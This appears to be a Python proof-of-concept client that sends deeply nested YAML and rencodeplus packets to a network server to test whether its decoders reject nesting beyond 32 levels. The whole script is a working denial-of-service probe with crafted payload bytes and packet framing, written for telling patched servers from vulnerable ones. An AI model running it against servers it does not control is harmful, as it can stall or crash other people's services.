#!/usr/bin/env python3
# Usage: python3 unbounded-packet-decoding-client.py HOST PORT [DEPTH]
#
# Send a deeply nested packet with each of the YAML and rencodeplus encoders.
# Both packets are decoded before the server decides whether the packet type
# is allowed. The fixed decoders reject nesting beyond 32 levels; older
# decoders build the nested value before any packet structure check can run.
# Inspect the server log to distinguish decoder rejection from later checks.

import socket
import struct
import sys


def yaml_payload(depth: int) -> bytes:
    # A two-item packet: ["probe", [[... [0] ...]]].
    return b"- probe\n- " + b"[" * depth + b"0" + b"]" * depth + b"\n"


def rencodeplus_payload(depth: int) -> bytes:
    # 0xc2: two-item list; 0x85: five-byte string; 0xc1: one-item list.
    # 0x00 is the integer zero. Fixed lists need no terminator.
    return b"\xc2\x85probe" + b"\xc1" * depth + b"\x00"


def send_packet(host: str, port: int, name: str, flags: int, payload: bytes) -> None:
    frame = struct.pack("!BBBBL", ord("P"), flags, 0, 0, len(payload)) + payload
    with socket.create_connection((host, port), timeout=10) as sock:
        sock.settimeout(3)
        sock.sendall(frame)
        print(f"sent {name} packet ({len(payload)} payload bytes)", flush=True)
        try:
            reply = sock.recv(1)
        except socket.timeout:
            print(f"{name}: no response within 3 seconds")
        else:
            print(f"{name}: server {'replied' if reply else 'closed the connection'}")


def main() -> int:
    if not 3 <= len(sys.argv) <= 4:
        print(f"Usage: {sys.argv[0]} HOST PORT [DEPTH]", file=sys.stderr)
        return 2
    host = sys.argv[1]
    port = int(sys.argv[2])
    depth = int(sys.argv[3]) if len(sys.argv) == 4 else 64
    if depth < 33:
        raise ValueError("DEPTH must exceed the fixed decoders' 32-level limit")

    # Each encoder gets a fresh connection so one rejection cannot hide the other.
    send_packet(host, port, "YAML", 0x04, yaml_payload(depth))
    send_packet(host, port, "rencodeplus", 0x10, rencodeplus_payload(depth))
    print("Inspect server logs for decoder errors (fixed) or later packet handling (vulnerable).")
    return 0


if __name__ == "__main__":
    sys.exit(main())
